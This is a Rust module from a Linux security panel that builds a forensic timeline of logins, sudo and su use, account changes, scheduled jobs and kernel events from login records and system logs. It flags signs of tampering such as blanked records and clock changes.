// Copyright (c) 2026 TRUValue Information Security
// truvis.thornton@truv.is
// https://truv.is
// SPDX-License-Identifier: MIT

//! What happened on this machine, on one time line: logins and refused ones, sudo, accounts, packages,
//! services, scheduled jobs, kernel events, clock changes, files created and changed in the places
//! that matter, programs still running, and the panel's own changes. Every source has its own format
//! and its own clock; an investigation needs them side by side (NIST SP 800-86, 4.2 and 6.3: the
//! sequence of events is reconstructed from several sources, each time stamp noted with its zone).
//!
//! | Source | Read from |
//! |---|---|
//! | logins, boots, clock changes | wtmp (utmp(5) records), or wtmpdb where it replaced it |
//! | refused logins | btmp |
//! | sshd, sudo, doas, su, account tools, cron, at, units, kernel | the journal, and syslog's files (auth.log or secure, cron, kern.log) for the time before it begins |
//! | packages | dpkg.log, dnf.rpm.log or dnf5.log, pacman.log |
//! | files | statx(2) of /etc, the homes' dot files, temporary, local program and unit directories |
//! | running programs | /proc |
//!
//! Of a log the parts that logrotate moved aside are read too, as far back as the window goes; the
//! compressed ones aren't, which is said then.
//!
//! Every source has a limit, and each kind of event and each place a share of its own: somebody who is
//! let in nowhere can still write ten thousand lines a minute, by trying to log in or by filling /tmp,
//! and must not push out the one line that matters. What is kept is the newest, and [`Timeline::read`]
//! says which limit was reached and from when on a source is whole.
//!
//! It only reads. A time stamp proves nothing by itself: root can set a file's times (T1070.006) and
//! edit every log here (T1070.002), so what matters is where the sources disagree. The birth time and
//! the change time can't be set with touch(1).
//!
//! [`csv`] writes what Timesketch reads (message, datetime, timestamp_desc:
//! <https://timesketch.org/guides/user/import-from-json-csv/>), [`bodyfile`] what mactime(1) of The
//! Sleuth Kit reads.

use std::collections::hash_map::Entry;
use std::collections::{BTreeMap, HashMap, HashSet, VecDeque};
use std::io::{BufRead, BufReader, Read, Seek, SeekFrom};
use std::ops::RangeInclusive;
use std::os::unix::fs::MetadataExt;
use std::path::PathBuf;

use serde::Serialize;

use crate::distro::Family;
use crate::fsys::Root;
use crate::security::Ctx;
use crate::sys::preload::Level;
use crate::util::{ellipsize, sanitize};

/// Where an event comes from, which is also what the page's tabs filter by.
#[derive(Clone, Copy, Debug, PartialEq, Eq, PartialOrd, Ord, Hash, Serialize)]
#[serde(rename_all = "kebab-case")]
pub enum Source {
    /// Somebody logged in, out, or was refused.
    Login,
    /// sudo, su, doas, polkit: somebody did something as another account.
    Privilege,
    /// An account, a group or a password changed.
    Account,
    /// A package was installed, upgraded or removed.
    Package,
    /// A file was created, or its content or its metadata changed.
    File,
    /// A unit started, stopped or failed.
    Service,
    /// A scheduled job ran.
    Job,
    /// Somebody typed a command (from a shell history that notes the time).
    Command,
    /// A program that still runs was started.
    Program,
    /// The machine started or stopped, or its clock was set.
    Machine,
    /// The kernel: crashes, modules, promiscuous mode, new USB devices, out of memory.
    Kernel,
    /// A change made with the panel.
    Panel,
}

impl Source {
    /// The word in the list and on the command line.
    pub fn label(self) -> &'static str {
        match self {
            Source::Login => "login",
            Source::Privilege => "privilege",
            Source::Account => "account",
            Source::Package => "package",
            Source::File => "file",
            Source::Service => "service",
            Source::Job => "job",
            Source::Command => "command",
            Source::Program => "program",
            Source::Machine => "machine",
            Source::Kernel => "kernel",
            Source::Panel => "panel",
        }
    }
}

/// One event.
#[derive(Clone, Debug, PartialEq, Serialize)]
pub struct Event {
    /// Seconds since 1970, UTC.
    pub at: i64,
    /// Where it comes from.
    pub source: Source,
    /// How much it matters by itself.
    pub level: Level,
    /// The account, where the source names one.
    pub who: String,
    /// What happened, in words.
    pub what: String,
    /// Where it is written: the file, or the journal.
    pub from: String,
    /// Why it deserves a look, with the ATT&CK technique; empty for ordinary events.
    pub why: String,
    /// How often it happened, where repeated events were folded into the first.
    pub times: usize,
    /// When it happened last, where it did more than once (0: it didn't).
    pub until: i64,
}

impl Event {
    /// An ordinary event. Of a very long text the start is kept, and how much more there is: anybody can write a
    /// message of megabytes into the journal, and all events are kept in memory.
    pub fn new(at: i64, source: Source, who: impl AsRef<str>, what: impl AsRef<str>, from: &str) -> Event {
        let what = what.as_ref();
        let what = match what.char_indices().nth(TEXT) {
            Some((end, _)) => sanitize(&format!("{}… (cut here, {} more characters)", &what[..end], what[end..].chars().count())),
            None => sanitize(what),
        };
        Event { at, source, level: Level::Info, who: sanitize(&ellipsize(who.as_ref(), NAME)), what, from: from.to_string(), why: String::new(), times: 1, until: 0 }
    }

    /// One that deserves a look, and why.
    pub fn flag(mut self, level: Level, why: &str) -> Event {
        self.level = level;
        self.why = why.to_string();
        self
    }
}

/// The time line, and what went into it.
#[derive(Clone, Debug, Default, Serialize)]
pub struct Timeline {
    /// From when, seconds since 1970.
    pub from: i64,
    /// Until when.
    pub to: i64,
    /// The events, oldest first.
    pub events: Vec<Event>,
    /// Each source: how many events it gave, or why it couldn't be read, or not all of it.
    pub read: Vec<(String, Result<usize, String>)>,
    /// The most events shown were reached: of some kinds the oldest are left out, and `read` says of
    /// which, and from when on they are all there.
    pub cut: bool,
}

/// At most this many events are kept.
const MAX_EVENTS: usize = 20_000;
/// So many characters of what happened are kept, and of an account's name (LOGIN_NAME_MAX).
const TEXT: usize = 4000;
const NAME: usize = 256;
/// At most this many files are looked at, fewer where their paths are longer than [`PATH`].
const MAX_FILES: usize = 400_000;
/// A path counts once more for each so many bytes of it: anybody can make files whose paths have thousands,
/// and all of them are kept in memory.
const PATH: usize = 256;
/// At most this many bytes of one log are read, the parts moved aside included.
const MAX_LOG: u64 = 64 << 20;
/// At most this many messages are asked of the journal for each of [`ASKED`].
const MAX_MESSAGES: usize = 50_000;
/// So many bytes of a message are always read: those of sudo and of Debian's cron are no longer. What is read of longer
/// ones beyond that shares [`ROOM`] for each of [`ASKED`], since it is judged, which takes time, and kept in part.
const SHORT: usize = 1200;
const ROOM: usize = 16 << 20;

/// How many each may have where all of them together may have `most`: who has fewer keeps everything, and
/// the others share alike what is left.
pub(super) fn share(sizes: &[usize], most: usize) -> usize {
    let mut v = sizes.to_vec();
    v.sort_unstable();
    let mut left = most;
    for (i, n) in v.iter().enumerate() {
        let each = left / (v.len() - i);
        if *n > each {
            return each;
        }
        left -= n;
    }
    most
}

// ------------------------------------------------------------------------------- times

/// A local date and time as seconds since 1970; None for one that doesn't exist.
pub fn local(y: i32, mo: i32, d: i32, h: i32, mi: i32, s: i32) -> Option<i64> {
    if !(1970..=2200).contains(&y) || !(1..=12).contains(&mo) || !(1..=31).contains(&d) || !(0..=24).contains(&h) || !(0..=59).contains(&mi) || !(0..=60).contains(&s) {
        return None;
    }
    // SAFETY: a zeroed tm is a valid argument; mktime reads and normalizes it.
    let mut tm: libc::tm = unsafe { std::mem::zeroed() };
    (tm.tm_year, tm.tm_mon, tm.tm_mday, tm.tm_hour, tm.tm_min, tm.tm_sec, tm.tm_isdst) = (y - 1900, mo - 1, d, h, mi, s, -1);
    // SAFETY: tm is initialized.
    let t = unsafe { libc::mktime(&mut tm) };
    // the 31st of a month with 30 days comes back as the 1st of the next
    (t != -1 && tm.tm_mday == d || h == 24).then_some(t as i64)
}

/// The numbers in a date or time ("2026-12-24T10:00:05"), as many as there are.
fn numbers(s: &str) -> Vec<i32> {
    s.split(|c: char| !c.is_ascii_digit()).filter(|p| !p.is_empty()).map_while(|p| p.parse().ok()).collect()
}

/// A moment a person or a log writes: "now", "90m" "2h" "3d" "1w" (that long before `now`),
/// "2026-12-24", "2026-12-24 10:00", with seconds, and with Z or +01:00 for another zone than this
/// machine's. None for anything else.
pub fn moment(s: &str, now: i64) -> Option<i64> {
    let s = s.trim();
    if s == "now" {
        return Some(now);
    }
    if let Some(n) = s.strip_suffix(['m', 'h', 'd', 'w'])
        && let Ok(n) = n.trim().parse::<i64>()
    {
        let unit = match s.as_bytes()[s.len() - 1] { b'm' => 60, b'h' => 3600, b'd' => 86_400, _ => 604_800 };
        return n.checked_mul(unit).filter(|n| *n >= 0).map(|n| (now - n).max(0));
    }
    let (date, rest) = s.split_at_checked(10)?;
    let b = date.as_bytes();
    if !(b[4] == b'-' && b[7] == b'-') {
        return None;
    }
    let d = numbers(date);
    let rest = rest.trim_start_matches(['T', ' ']);
    // the zone: Z, +01:00, +0100
    let (time, zone) = match rest.find(['Z', '+', '-']) {
        Some(i) => (&rest[..i], Some(&rest[i..])),
        None => (rest, None),
    };
    let t = numbers(time.split(['.', ',']).next().unwrap_or(""));
    let [y, mo, day] = d[..] else { return None };
    if !time.trim().is_empty() && t.len() < 2 || t.len() > 3 {
        return None;
    }
    let (h, mi, se) = (t.first().copied().unwrap_or(0), t.get(1).copied().unwrap_or(0), t.get(2).copied().unwrap_or(0));
    let Some(z) = zone else { return local(y, mo, day, h, mi, se) };
    if !(1..=12).contains(&mo) || !(1..=31).contains(&day) || h > 24 || mi > 59 || se > 60 {
        return None;
    }
    let utc = crate::util::epoch_of(y.into(), mo.into(), day.into(), h.into(), mi.into(), se.into())? as i64;
    let digits: String = z.chars().filter(char::is_ascii_digit).collect();
    let off = match digits.len() {
        0 if z.starts_with('Z') => 0,
        2 => digits.parse::<i64>().ok()? * 3600,
        4 => digits[..2].parse::<i64>().ok()? * 3600 + digits[2..].parse::<i64>().ok()? * 60,
        _ => return None,
    };
    Some(if z.starts_with('-') { utc + off } else { utc - off })
}

/// "Dec 24 10:00:05", the traditional syslog stamp, which has no year: the last such day before `now`, by this
/// machine's own calendar, whose year can be another than UTC's.
fn syslog_moment(s: &str, now: i64) -> Option<i64> {
    const M: [&str; 12] = ["Jan", "Feb", "Mar", "Apr", "May", "Jun", "Jul", "Aug", "Sep", "Oct", "Nov", "Dec"];
    let mut w = s.split_whitespace();
    let name = w.next()?;
    let mo = M.iter().position(|m| *m == name)? as i32 + 1;
    let d: i32 = w.next()?.parse().ok()?;
    let t = numbers(w.next()?);
    let [h, mi, se] = t[..] else { return None };
    let year: i32 = stamp(now).get(..4)?.parse().ok()?;
    [year, year - 1].into_iter().filter_map(|y| local(y, mo, d, h, mi, se)).find(|t| *t <= now + 86_400)
}

/// A moment as local "2026-12-24 10:00:05".
pub fn stamp(at: i64) -> String {
    crate::util::fmt_stamp(at).get(..19).unwrap_or("").to_string()
}

// ------------------------------------------------------------------------------- login records

/// The size of a utmp record, and where its time is: ut_type at 0, ut_line[32] at 8, ut_user[32] at 44,
/// ut_host[256] at 76, ut_tv after them (utmp(5)). glibc keeps the 32-bit time of the older systems
/// where a machine can run their programs, x86-64 and riscv64 among them; the others have a session and
/// a time of 64 bits (__WORDSIZE_TIME64_COMPAT32 in bits/wordsize.h). The libc crate's utmpx is no help:
/// musl's differs, and the files are glibc's.
const RECORD: (usize, usize) = if cfg!(any(target_arch = "aarch64", target_arch = "s390x", target_arch = "loongarch64")) { (400, 344) } else { (384, 340) };

/// The records of a wtmp or btmp file, oldest first: (type, line, user, host, time).
fn records(bytes: &[u8], (size, time): (usize, usize)) -> impl Iterator<Item = (i16, String, String, String, i64)> + '_ {
    let text = |b: &[u8]| String::from_utf8_lossy(&b[..b.iter().position(|c| *c == 0).unwrap_or(b.len())]).into_owned();
    // the 32 bits are read without a sign, which lasts until 2106
    let at = move |r: &[u8]| if size == 400 { r[time..].first_chunk().map_or(0, |b| i64::from_ne_bytes(*b).clamp(0, 1 << 40)) } else { r[time..].first_chunk().map_or(0, |b| i64::from(u32::from_ne_bytes(*b))) };
    bytes.chunks_exact(size).map(move |r| (i16::from_ne_bytes([r[0], r[1]]), text(&r[8..40]), text(&r[44..76]), text(&r[76..332]), at(r)))
}

/// wtmp as events: logins, logouts (the end of a session says on which terminal), boots, shutdowns and
/// clock changes. A record whose time is zero in the middle of the file is one somebody blanked.
pub fn wtmp_events(bytes: &[u8], file: &str) -> Vec<Event> {
    let mut out = Vec::new();
    // who is on which terminal, for the record that ends the session (it has no name)
    let mut on: HashMap<String, String> = HashMap::new();
    let mut last = 0;
    let mut clock: Option<i64> = None;
    for (kind, line, user, host, at) in records(bytes, RECORD) {
        if at == 0 && kind == 0 && last > 0 {
            out.push(Event::new(last, Source::Login, "", "a login record was blanked after this one", file).flag(Level::Alert, "records are only appended here: zeroes in the middle are the trace of a log cleaner (T1070.002)"));
            continue;
        }
        if at == 0 {
            continue;
        }
        // records are appended as things happen: a jump back is a clock set back, or an edited file
        if last > at + 3600 && clock.is_none() {
            out.push(Event::new(at, Source::Login, "", format!("the login records jump back from {}", stamp(last)), file).flag(Level::Review, "the clock was set back, or records were inserted (T1070.006)"));
        }
        last = at;
        match kind {
            2 => out.push(Event::new(at, Source::Machine, "", format!("the machine started (kernel {})", if host.is_empty() { "unknown" } else { &host }), file)),
            1 if user == "shutdown" => out.push(Event::new(at, Source::Machine, "", "the machine was shut down", file)),
            4 => clock = Some(at),
            3 => {
                if let Some(old) = clock.take() {
                    let by = at - old;
                    let e = Event::new(at, Source::Machine, "", format!("the clock was set {} by {}", if by < 0 { "back" } else { "forward" }, crate::util::fmt_duration(by.unsigned_abs())), file);
                    out.push(if by.abs() > 300 { e.flag(Level::Review, "every time stamp around it is off by that much (T1070.006)") } else { e });
                }
            }
            7 => {
                on.insert(line.clone(), user.clone());
                let from = if host.is_empty() || host.starts_with(':') { "here".to_string() } else { format!("from {host}") };
                let e = Event::new(at, Source::Login, &user, format!("logged in {from} on {line}"), file);
                out.push(if user == "root" && from != "here" { e.flag(Level::Review, "root logged in over the network: usually nobody should have to (T1078.003)") } else { e });
            }
            8 => {
                if let Some(u) = on.remove(&line) {
                    out.push(Event::new(at, Source::Login, u, format!("logged out of {line}"), file));
                }
            }
            _ => {}
        }
    }
    out
}

/// btmp as events: one per source and name tried, with how often and until when. On a machine that faces
/// the internet they are thousands.
pub fn btmp_events(bytes: &[u8], file: &str, from: i64, to: i64, known: &[String]) -> Vec<Event> {
    let mut by: BTreeMap<(String, String), (i64, i64, usize)> = BTreeMap::new();
    for (_, line, user, host, at) in records(bytes, RECORD) {
        if at < from || at > to {
            continue;
        }
        let e = by.entry((if host.is_empty() { line } else { host }, user)).or_insert((at, at, 0));
        *e = (e.0.min(at), e.1.max(at), e.2 + 1);
    }
    by.into_iter()
        .map(|((host, user), (first, last, n))| {
            let mut e = Event::new(first, Source::Login, &user, format!("{REFUSED}, from {host}"), file);
            (e.times, e.until) = (n, if n > 1 { last } else { 0 });
            if n >= 5 && known.contains(&user) { e.flag(Level::Review, "somebody tries a name that exists here (T1110.001)") } else { e }
        })
        .collect()
}

// ------------------------------------------------------------------------------- the journal

/// `e` with what the command `c` in it shows, the plainest sign of several, or that it is too long to be judged whole.
fn judged(e: Event, c: &str) -> Event {
    match (crate::security::script::judge(c, false).iter().max_by_key(|s| s.sure), crate::sys::suspect::out_of_sight(c)) {
        (Some(s), _) => e.flag(if s.sure { Level::Alert } else { Level::Review }, s.what),
        (None, Some(long)) => e.flag(Level::Review, &format!("the command {long}")),
        (None, None) => e,
    }
}

/// How the text of a refused login begins, for [`refused`].
const REFUSED: &str = "refused";

/// Somebody was turned away: what a stranger can cause as often as he likes.
fn refused(e: &Event) -> bool {
    matches!(e.source, Source::Login | Source::Privilege) && [REFUSED, "SSH login refused", "SSH: too many attempts", "sudo refused", "doas refused"].iter().any(|p| e.what.starts_with(p))
}

/// Why sudo writes one of its lines, where it says so in front of the fields: a refusal, or only a
/// complaint ("unable to open /run/sudo/ts/al : Permission denied"), after which the command can run.
/// The refusals are those of sudo's plugins/sudoers (logging.c, sudoers.c, auth/pam.c).
const REFUSALS: &[&str] = &[
    "incorrect password attempt", "password is required", "NOT in sudoers", "NOT authorized", "not allowed", "rejected", "no tty", "unknown user", "unknown group", "invalid shell", "expired", "validation failure", "authentication error", "authentication failure", "management error", "approval failed",
];

/// What sudo wrote about one command. After "alice : " come, in this order and each only where there is
/// one, the reason of a refusal or a complaint, HOST, TTY, CHROOT, PWD, USER, GROUP, TSID, ENV and COMMAND,
/// as `NAME=value` with " ; " between them (new_logline in sudo's lib/eventlog/eventlog.c; sudo-rs has TTY,
/// PWD, USER and COMMAND). Only control characters are escaped in a value, and the directory, the
/// variables and the command are whatever the person chose: where a field stands there twice, one of them
/// is made up, and the line is shown whole. A line too long for syslog goes on in the next messages, which
/// sudo begins with the name and "(command continued)", and sudo-rs with "[...]" and nothing else.
fn sudo_event(at: i64, msg: &str, from: &str) -> Option<Event> {
    const FIELDS: [&str; 9] = ["HOST=", "TTY=", "CHROOT=", "PWD=", "USER=", "GROUP=", "TSID=", "ENV=", "COMMAND="];
    const TWICE: &str = "a directory, a variable or an argument imitates sudo's own fields, so who ran what can be read in two ways: look at the whole line (T1036)";
    let clean = crate::report::process::logged_without_secrets;
    let ev = |who: &str, what: String| Event::new(at, Source::Privilege, who, what, from);
    let rest = |who: &str, more: &str| {
        let e = judged(ev(who, format!("sudo, the rest of that command: {}", crate::report::process::continued_without_secrets(more))), more);
        let fields = more.contains("COMMAND=") || more.contains(" ; USER=");
        if e.level != Level::Alert && fields { e.flag(Level::Review, "sudo's own fields in the rest of a long line: the directory before them is that long, or an argument imitates them, so look at the whole line (T1036)") } else { e }
    };
    if let Some(more) = msg.strip_prefix("[...] ") {
        return Some(rest("", more.strip_suffix(" [...]").unwrap_or(more).trim()));
    }
    let (who, line) = msg.split_once(" : ")?;
    let line = line.trim_start();
    if let Some(more) = line.strip_prefix("(command continued) ") {
        return Some(rest(who, more));
    }
    let start = std::iter::once(0).chain(line.match_indices(" ; ").map(|(i, _)| i + 3)).find(|i| FIELDS.iter().any(|f| line[*i..].starts_with(f)));
    let (reason, fields) = line.split_at(start.unwrap_or(line.len()));
    let reason = reason.trim_end().trim_end_matches(" ;");
    // what a field holds, and whether it is there more than once
    let field = |name: &str| {
        let mut v = std::iter::once(0).chain(fields.match_indices(" ; ").map(|(i, _)| i + 3)).filter(|i| fields[*i..].starts_with(name)).map(|i| &fields[i + name.len()..]);
        (v.next(), v.next().is_some())
    };
    let ((command, c2), (user, u2)) = (field("COMMAND="), field("USER="));
    let refusal = REFUSALS.iter().any(|r| reason.contains(r));
    let why = if reason.contains("password") { "no password, or a wrong one: the command didn't run (T1548.003)" } else { "refused: the account may not do that, and the command didn't run (T1548.003)" };
    let Some(command) = command else {
        // the directory in front of the command filled the message. All of these look alike, so it doesn't begin like
        // those that [`merge`] folds: each belongs to the command next to it
        return refusal.then(|| ev(who, format!("sudo: refused ({reason}), and the command is under \"the rest of that command\", at the same time")).flag(Level::Review, why));
    };
    let what = clean(if c2 || u2 { fields } else { command });
    if refusal {
        return Some(ev(who, format!("sudo refused ({reason}): {what}")).flag(Level::Review, if c2 || u2 { TWICE } else { why }));
    }
    if !reason.is_empty() {
        return Some(ev(who, format!("sudo complained ({reason}) about: {what}")));
    }
    if c2 || u2 {
        let e = judged(ev(who, format!("sudo: {what}")), command);
        return Some(if e.level == Level::Alert { e } else { e.flag(Level::Review, TWICE) });
    }
    let user = user.and_then(|u| u.split(" ; ").next()).map(|u| format!(" as {u}")).unwrap_or_default();
    Some(judged(ev(who, format!("sudo{user}: {what}")), command))
}

/// What OpenDoas wrote (doas.c, pam.c): "alice ran command /bin/sh as root from /home/alice", "command not
/// permitted for alice: /bin/sh", "failed auth for alice". Command and directory are the person's own words.
fn doas_event(at: i64, msg: &str, from: &str) -> Option<Event> {
    let clean = crate::report::process::line_without_secrets;
    let ev = |who: &str, what: String| Event::new(at, Source::Privilege, who, what, from);
    if let Some((who, c)) = msg.strip_prefix("command not permitted for ").and_then(|r| r.split_once(": ")) {
        return Some(ev(who, format!("doas refused: {}", clean(c))).flag(Level::Review, "the account may not do that, and the command didn't run (T1548.003)"));
    }
    if let Some(who) = msg.strip_prefix("failed auth for ") {
        return Some(ev(who, "doas: wrong password".into()));
    }
    let (who, rest) = msg.split_once(" ran command ")?;
    let mut v = rest.match_indices(" as ").filter_map(|(i, a)| rest[i + a.len()..].split_once(' ').filter(|(_, r)| r.starts_with("from /")).map(|(u, _)| (u, &rest[..i])));
    let (user, c) = v.next()?;
    if v.next().is_some() {
        let e = judged(ev(who, format!("doas: {}", clean(rest))), rest);
        return Some(if e.level == Level::Alert { e } else { e.flag(Level::Review, "a directory or an argument imitates doas's own words, so who ran what can be read in two ways (T1036)") });
    }
    Some(judged(ev(who, format!("doas as {user}: {}", clean(c))), c))
}

/// Who and from where in sshd's "Failed password for [invalid user ]NAME from ADDRESS port N ssh2[: KEY]"
/// (auth_log in auth.c): the name, the address, what follows "ssh2: ", and another address that could be
/// meant. The name is what a stranger typed, up to 100 characters with blanks among them, so it can hold a
/// whole such ending itself: the last one in the message is sshd's own. Only a certificate's name in KEY
/// can imitate one after it, and then both are said.
fn caller(msg: &str) -> Option<(&str, &str, &str, Option<&str>)> {
    let rest = msg.split_once(" for ")?.1;
    let rest = rest.strip_prefix("invalid user ").unwrap_or(rest);
    let end = |(i, from): (usize, &str)| {
        let (host, after) = rest[i + from.len()..].split_once(' ')?;
        let after = after.strip_prefix("port ")?.trim_start_matches(|c: char| c.is_ascii_digit());
        Some((&rest[..i], host, after.strip_prefix(" ssh2").unwrap_or(after)))
    };
    let ends: Vec<(&str, &str, &str)> = rest.match_indices(" from ").filter_map(end).collect();
    let (who, host, after) = *ends.last()?;
    let other = ends.iter().map(|e| e.1).find(|h| *h != host).filter(|_| !matches!(after.trim(), "" | "[preauth]"));
    Some((who, host, after.strip_prefix(": ").unwrap_or(""), other))
}

/// What one log message is, by the program that wrote it; None for the ones that say nothing about who
/// did what.
pub fn message(at: i64, program: &str, msg: &str, from: &str) -> Option<Event> {
    let msg = msg.trim();
    let after = |p: &str| msg.split_once(p).map(|(_, r)| r);
    let word = |s: &str| s.split([' ', ',', ':']).next().unwrap_or("").trim_matches(['\'', '"']).to_string();
    let field = |k: &str| after(k).map(word).unwrap_or_default();
    let ev = |s, who: &str, what: String| Some(Event::new(at, s, who, what, from));
    match program {
        p if p.starts_with("sshd") => {
            let doubt = |e: Event, other: Option<&str>| match other {
                Some(o) => {
                    let what = format!("{} (or from {o})", e.what);
                    Event { what: sanitize(&what), ..e }.flag(Level::Review, "the name or the certificate imitates sshd's own words: either address can be the real one (T1036)")
                }
                None => e,
            };
            if let Some(r) = msg.strip_prefix("Accepted ") {
                let (who, host, key, other) = caller(msg)?;
                let e = Event::new(at, Source::Login, who, format!("SSH login with {} from {host}{}", word(r), if key.is_empty() { String::new() } else { format!(", key {key}") }), from);
                return Some(doubt(if who == "root" { e.flag(Level::Review, "root logged in over the network: usually nobody should have to (T1078.003)") } else { e }, other));
            }
            if let Some(r) = msg.strip_prefix("Failed ") {
                let (who, host, _, other) = caller(msg)?;
                let known = if msg.contains(" for invalid user ") { ", no such account" } else { "" };
                return Some(doubt(Event::new(at, Source::Login, who, format!("SSH login refused ({}) from {host}{known}", word(r)), from), other));
            }
            if msg.contains("maximum authentication attempts exceeded") {
                let (who, host, ..) = caller(msg)?;
                return ev(Source::Login, who, format!("SSH: too many attempts from {host}"));
            }
            None
        }
        "sudo" | "sudo-rs" => {
            if msg.starts_with("pam_") {
                return if msg.contains("authentication failure") { ev(Source::Privilege, &field("ruser="), "sudo: wrong password".into()) } else { None };
            }
            sudo_event(at, msg, from)
        }
        "doas" => doas_event(at, msg, from),
        "su" | "su-l" | "runuser" => {
            let to = after("(to ").map(|r| r.split(')').next().unwrap_or("").to_string())?;
            let who = msg.split_once(") ").map(|(_, r)| word(r)).unwrap_or_default();
            if msg.contains("FAILED") {
                return Some(Event::new(at, Source::Privilege, &who, format!("su to {to} refused"), from).flag(Level::Review, "a wrong password for another account (T1548)"));
            }
            ev(Source::Privilege, &who, format!("su to {to}"))
        }
        "pkexec" | "polkitd" if msg.contains("COMMAND=") || msg.contains("Executing command") => ev(Source::Privilege, &word(msg), format!("polkit: {}", ellipsize(&crate::report::process::line_without_secrets(msg), 200))),
        "useradd" | "adduser" if msg.starts_with("new user: ") => {
            let (n, uid) = (field("name="), field("UID="));
            let e = Event::new(at, Source::Account, &n, format!("account made (UID {uid}, shell {})", field("shell=")), from);
            Some(if uid == "0" { e.flag(Level::Alert, "a second account with UID 0 is root under another name (T1136.001)") } else { e.flag(Level::Review, "a new account: expected? (T1136.001)") })
        }
        // the same again for the file with the groups' passwords, /etc/gshadow
        "useradd" | "adduser" | "usermod" | "gpasswd" | "groupmems" | "userdel" | "groupadd" | "groupdel" | "groupmod" if msg.contains("shadow group") || msg.contains("/etc/gshadow") => None,
        "useradd" | "adduser" if !msg.starts_with("add '") => None,
        // shadow's usermod.c, useradd.c and gpasswd.c: "add 'bob' to group 'sudo'", "user bob added by root to group
        // wheel", "members of group wheel set by root to bob"
        "useradd" | "adduser" | "usermod" | "gpasswd" | "groupmems" => {
            let who = after("user '").or_else(|| after("add '")).or_else(|| after("delete '")).map(|r| r.split('\'').next().unwrap_or("").to_string()).unwrap_or_else(|| msg.strip_prefix("user ").map(word).unwrap_or_default());
            let e = Event::new(at, Source::Account, who, ellipsize(msg, 160), from);
            if msg.contains(" UID from '") && msg.ends_with(" to '0'") {
                return Some(e.flag(Level::Alert, "an account with UID 0 is root under another name (T1098)"));
            }
            let group = msg.rsplit_once(" group ").map(|(_, r)| word(r)).unwrap_or_default();
            let can = crate::sys::users::privileged(&group);
            let grown = msg.contains("add '") || msg.contains(" added by ") || msg.starts_with("members of group ") || msg.starts_with("administrators of group ");
            Some(if grown && !can.is_empty() { e.flag(Level::Review, &format!("the group {group}: {can} (T1098.007)")) } else { e })
        }
        "userdel" | "groupadd" | "groupdel" | "groupmod" | "chage" | "chfn" | "chsh" => ev(Source::Account, &after("name=").or_else(|| after("user '")).map(word).unwrap_or_default(), ellipsize(msg, 160)),
        "passwd" | "chpasswd" | "unix_chkpwd" if msg.contains("password changed for") => ev(Source::Account, &field("password changed for "), "password changed".into()),
        // cron and cronie: "(root) CMD (/usr/local/bin/backup)"; cronie's program calls itself CROND as it runs a job
        p if matches!(p.to_ascii_lowercase().as_str(), "cron" | "crond") => {
            let who = msg.strip_prefix('(').and_then(|r| r.split(')').next()).unwrap_or("");
            let c = after(" CMD (")?;
            let c = c.strip_suffix(')').unwrap_or(c).trim();
            Some(judged(Event::new(at, Source::Job, who, format!("ran: {}", crate::report::process::line_without_secrets(c)), from), c))
        }
        // "Job `cron.daily' started", and once more as it ends
        "anacron" => ev(Source::Job, "", format!("ran: {}", after("Job `")?.split_once("' started")?.0)),
        // Red Hat's at: "Starting job 5 (a0000501c2b1f7) for user 'root' (0)"; Debian's says nothing
        "atd" => ev(Source::Job, after(" for user '")?.split('\'').next().unwrap_or(""), format!("ran: at job {}", word(msg.strip_prefix("Starting job ")?))),
        "kernel" => {
            let s = |l, why: &str| Some(Event::new(at, Source::Kernel, "", ellipsize(msg, 200), from).flag(l, why));
            if msg.contains("module verification failed") || msg.contains("loading out-of-tree module") {
                return s(Level::Review, "a module that isn't the kernel's own was loaded (T1547.006)");
            }
            // what bridges and containers do all day: their own ends of virtual cables
            let cable = msg.trim_start_matches("device ").split([' ', ':']).next().is_some_and(|i| ["veth", "tap", "vnet", "cali", "lxc", "cni", "fwpr", "fwln"].iter().any(|p| i.starts_with(p)));
            if msg.contains("entered promiscuous mode") && !cable {
                return s(Level::Review, "an interface reads everybody's traffic: a capture, a bridge or a container (T1040)");
            }
            if msg.contains(" segfault at ") || msg.contains("general protection fault") {
                return s(Level::Review, "a program crashed: a bug, or an attempt to exploit it (T1211)");
            }
            if msg.contains("Out of memory: Killed process") || msg.contains("oom-kill:") && !msg.contains("constraint") {
                return s(Level::Review, "memory ran out, and the kernel ended a program");
            }
            if msg.contains("New USB device found") || msg.contains("Direct-Access") {
                return s(Level::Info, "");
            }
            if msg.contains("audit: backlog limit exceeded") || msg.contains("audit_lost") {
                return s(Level::Review, "the audit log lost events here (T1685.004)");
            }
            if msg.contains("I/O error") || msg.contains("EXT4-fs error") || msg.contains("Corruption of in-memory data") {
                return s(Level::Review, "a disk or a file system reports damage");
            }
            None
        }
        _ => None,
    }
}

/// What the journal is asked for, each by itself, so that a flood of one (refused logins, a firewall that
/// logs every packet it drops) leaves the others whole: the events it gives, what it is, and the programs
/// whose messages say who did what (none: systemd's units, by [`UNITS`], and the kernel).
const ASKED: &[(Source, &str, &[&str])] = &[
    (Source::Login, "sshd", &["sshd", "sshd-session", "sshd-auth"]),
    (Source::Privilege, "sudo and su", &["sudo", "sudo-rs", "doas", "su", "su-l", "pkexec", "polkitd"]),
    (Source::Account, "the account tools", &["useradd", "adduser", "usermod", "userdel", "groupadd", "groupdel", "groupmod", "gpasswd", "groupmems", "passwd", "chpasswd", "chage", "chsh", "chfn"]),
    (Source::Job, "scheduled jobs", &["CRON", "cron", "CROND", "crond", "anacron", "atd"]),
    (Source::Service, "units", &[]),
    (Source::Kernel, "the kernel", &[]),
];
/// Where syslog writes the same into files (rsyslog's rules on Debian, Ubuntu and the Red Hat family): the
/// events, and the names in /var/log, of which the first that is there counts.
const FILES: &[(&[Source], &[&str])] = &[
    (&[Source::Login, Source::Privilege, Source::Account], &["auth.log", "secure"]),
    (&[Source::Job], &["cron", "cron.log", "syslog", "messages"]),
    (&[Source::Kernel], &["kern.log", "messages", "syslog"]),
];
/// systemd's own messages by their IDs (sd-messages.h): what each says.
const UNITS: &[(&str, &str, Level)] = &[
    ("39f53479d3a045ac8e11786248231fbf", "started", Level::Info),
    ("9d1aaa27d60140bd96365438aad20286", "stopped", Level::Info),
    ("be02cf6855d2428ba40df7e9d022f03d", "couldn't be started", Level::Review),
    ("d9b373ed55a64feb8242e02dbe79a49c", "failed", Level::Review),
    ("fe6faa94e7774663a0da52717891d8ef", "ran out of memory", Level::Review),
    ("fc2e22bc6ee647b6b90729ab34a250b1", "crashed", Level::Review),
    ("c7a787079b354eaaa9e77b371893cd27", "the clock was set", Level::Review),
    ("45f82f4aef7a4bbf942ce861d1f20990", "the time zone was changed", Level::Info),
];

